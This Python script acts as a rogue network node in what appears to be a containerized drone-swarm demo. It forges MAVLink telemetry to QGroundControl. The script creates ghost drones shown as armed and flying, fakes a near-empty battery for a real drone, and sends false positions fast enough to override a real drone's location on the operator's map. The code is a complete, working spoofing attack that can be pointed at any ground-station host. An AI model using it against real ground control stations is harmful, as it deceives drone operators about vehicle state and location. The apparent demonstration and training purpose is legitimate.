#!/usr/bin/env python3
"""A rogue node on the swarm network: injects fake MAVLink telemetry at QGroundControl, so the operator's screen lies.

It is console-only on purpose. Every frame goes to the laptop's QGroundControl port (UDP 14550) and nowhere else -
not to ground control, not to any drone's autopilot - so what it shows never changes how the swarm flies.
The swarm agent writes /data/network/attack.json (swarm.sh attack ...); this reads it once a second and, while an
attack is on, sends its fake frames at about 2 Hz. 'attack off' clears the file and this goes quiet.
"""
import json
import os
import socket
import time

from pymavlink import mavutil
from pymavlink.dialects.v20 import ardupilotmega as mavlink2

STATUS_DIR = os.environ.get("STATUS_DIR", "/data/network")
ATTACK_STATE = os.path.join(STATUS_DIR, "attack.json")
# Where QGroundControl listens, same as each drone's third telemetry copy (drone.sh): the laptop over host-gateway.
QGC_HOST = os.environ.get("QGC_HOST", "host.docker.internal")
QGC_PORT = int(os.environ.get("QGC_PORT", "14550"))
SEND_HZ = float(os.environ.get("SEND_HZ", "2"))        # how often the fake frames go out (ghost drones)
# Spoofs that overwrite a real vehicle's telemetry have to out-rate its real frames, or QGroundControl blinks
# between the truth and the lie. These go out much faster than the real link so the fake wins and holds.
BATTERY_HZ = float(os.environ.get("BATTERY_HZ", "10"))    # battery-spoof: drown out the real BATTERY_STATUS/SYS_STATUS
LOCATION_HZ = float(os.environ.get("LOCATION_HZ", "40"))  # location-spoof: drown out the real GLOBAL_POSITION_INT
POLL_SECONDS = float(os.environ.get("POLL_SECONDS", "1"))  # how often we re-read attack.json
LOG_SECONDS = float(os.environ.get("LOG_SECONDS", "2.5"))  # how often we append a progress line to the attack log


def read_attack():
    """The current attack, or None when there is nothing to do. A missing or half-written file just means 'quiet'."""
    try:
        doc = json.load(open(ATTACK_STATE))
    except (OSError, ValueError):
        return None
    return doc if doc.get("active") else None


class Injector:
    def __init__(self):
        # One plain UDP socket aimed only at QGroundControl. No autopilot, no drone, nothing on the flight path.
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.target = (socket.gethostbyname(QGC_HOST), QGC_PORT)
        # Each ghost needs its own encoder so its system id rides in the MAVLink header; that is what QGC sorts by.
        self.encoders = {}
        # Logging: the running frame count for the current attack, and the run we are counting.
        self.logpath = os.path.join(STATUS_DIR, "attack.log")
        self.frames = 0
        self.run_attack = None

    def append_log(self, msg):
        try:
            with open(self.logpath, "a") as log:
                log.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} | attacker | {msg}\n")
        except OSError:
            pass

    def where(self, attack):
        """The part of a log line that says who the attack is aimed at."""
        if attack.get("attack") == "ghost-drones":
            return f"for sysids {attack.get('ids', [51, 52, 53])}"
        return f"at drone {attack.get('target', 2)}"

    def encoder_for(self, sysid):
        enc = self.encoders.get(sysid)
        if enc is None:
            # Component 1, like a real autopilot, so QGroundControl treats the ghost as a vehicle and not a side gadget.
            enc = mavlink2.MAVLink(None, srcSystem=sysid, srcComponent=1)
            self.encoders[sysid] = enc
        return enc

    def send(self, enc, msg):
        data = msg.pack(enc)
        enc.seq = (enc.seq + 1) % 256
        self.sock.sendto(bytes(data), self.target)
        self.frames += 1

    # ---------------------------------------------------------------- the attacks
    def ghost_drones(self, attack, now):
        """Phantom vehicles: a HEARTBEAT (so QGC lists each one) plus a GLOBAL_POSITION_INT (so it draws it)."""
        ids = attack.get("ids", [51, 52, 53])
        lat = attack.get("lat", 37.23010)
        lon = attack.get("lon", -80.41320)
        alt_amsl = attack.get("alt_amsl", 659.0)
        rel_alt = attack.get("rel_alt", 25.0)
        for n, sysid in enumerate(ids):
            enc = self.encoder_for(sysid)
            # GUIDED mode, armed and active, so each ghost looks like a drone that is up and flying.
            self.send(enc, enc.heartbeat_encode(
                mavutil.mavlink.MAV_TYPE_QUADROTOR, mavutil.mavlink.MAV_AUTOPILOT_ARDUPILOTMEGA,
                mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED | mavutil.mavlink.MAV_MODE_FLAG_SAFETY_ARMED,
                4, mavutil.mavlink.MAV_STATE_ACTIVE))
            # Fan the ghosts out a few metres apart (about 0.00012 deg ~ 13 m) so they don't stack on one pin.
            glat = lat + 0.00012 * n
            self.send(enc, enc.global_position_int_encode(
                int(now * 1000) % 2**32, int(glat * 1e7), int(lon * 1e7),
                int(alt_amsl * 1000), int(rel_alt * 1000), 0, 0, 0, 65535))

    def battery_spoof(self, attack, now):
        """A critical battery for one real vehicle: BATTERY_STATUS plus SYS_STATUS carrying its system id, so
        QGroundControl shows that drone almost empty and raises its low-battery warning. The drone flies on fine."""
        target = attack.get("target", 2)
        remaining = int(attack.get("remaining", 5))             # percent left
        millivolts = int(attack.get("voltage_v", 11.0) * 1000)  # pack voltage in mV
        enc = self.encoder_for(target)
        # One cell carries the pack voltage; the rest are 0xFFFF "not present", as the message expects. -1 = unknown.
        voltages = [millivolts] + [0xFFFF] * 9
        self.send(enc, enc.battery_status_encode(
            id=0, battery_function=mavutil.mavlink.MAV_BATTERY_FUNCTION_ALL,
            type=mavutil.mavlink.MAV_BATTERY_TYPE_LIPO, temperature=32767, voltages=voltages,
            current_battery=-1, current_consumed=-1, energy_consumed=-1, battery_remaining=remaining))
        self.send(enc, enc.sys_status_encode(
            onboard_control_sensors_present=0, onboard_control_sensors_enabled=0, onboard_control_sensors_health=0,
            load=0, voltage_battery=millivolts, current_battery=-1, battery_remaining=remaining,
            drop_rate_comm=0, errors_comm=0, errors_count1=0, errors_count2=0, errors_count3=0, errors_count4=0))

    def location_spoof(self, attack, now):
        """Move one real vehicle on the map: a GLOBAL_POSITION_INT with its system id, at a fake spot.
        The real drone keeps sending its true position too, so this only wins while we out-rate the real link -
        it is a race, which is why the run loop sends this attack faster (see rate_for). QGC shows whichever
        frame arrived last, so at a higher rate the map pin sits on the lie."""
        target = attack.get("target", 2)
        lat = attack.get("lat", 37.23410)
        lon = attack.get("lon", -80.41390)
        alt_amsl = attack.get("alt_amsl", 654.0)
        rel_alt = attack.get("rel_alt", 20.0)
        enc = self.encoder_for(target)
        self.send(enc, enc.global_position_int_encode(
            int(now * 1000) % 2**32, int(lat * 1e7), int(lon * 1e7),
            int(alt_amsl * 1000), int(rel_alt * 1000), 0, 0, 0, 65535))

    def rate_for(self, attack):
        # A spoof that overwrites a real vehicle out-runs its real telemetry; ghosts have no real frames to beat.
        return {"battery-spoof": BATTERY_HZ, "location-spoof": LOCATION_HZ}.get(attack.get("attack"), SEND_HZ)

    def tick(self, attack, now):
        kind = attack.get("attack")
        if kind == "ghost-drones":
            self.ghost_drones(attack, now)
        elif kind == "battery-spoof":
            self.battery_spoof(attack, now)
        elif kind == "location-spoof":
            self.location_spoof(attack, now)

    def run(self):
        print(f"attacker: injecting to QGroundControl at {self.target[0]}:{self.target[1]} when an attack is on",
              flush=True)
        attack = None
        next_poll = next_send = next_log = 0.0
        announced = None
        while True:
            now = time.time()
            if now >= next_poll:
                attack = read_attack()
                next_poll = now + POLL_SECONDS
                tag = attack.get("id") if attack else None
                if tag != announced:
                    print(f"attacker: {attack['attack']} ON" if attack else "attacker: quiet", flush=True)
                    announced = tag
                    # A run ended or changed: log the finishing run's total, then start a fresh count.
                    if self.run_attack is not None:
                        self.append_log(f"{self.run_attack['attack']} stopped: {self.frames} frames total "
                                        f"{self.where(self.run_attack)}")
                    self.frames = 0
                    self.run_attack = attack
                    next_log = now + LOG_SECONDS
            if attack and now >= next_send:
                self.tick(attack, now)
                next_send = now + 1.0 / self.rate_for(attack)
            if self.run_attack and now >= next_log:
                self.append_log(f"{self.run_attack['attack']}: injected {self.frames} frames "
                                f"{self.where(self.run_attack)}")
                next_log = now + LOG_SECONDS
            time.sleep(0.05)


if __name__ == "__main__":
    Injector().run()
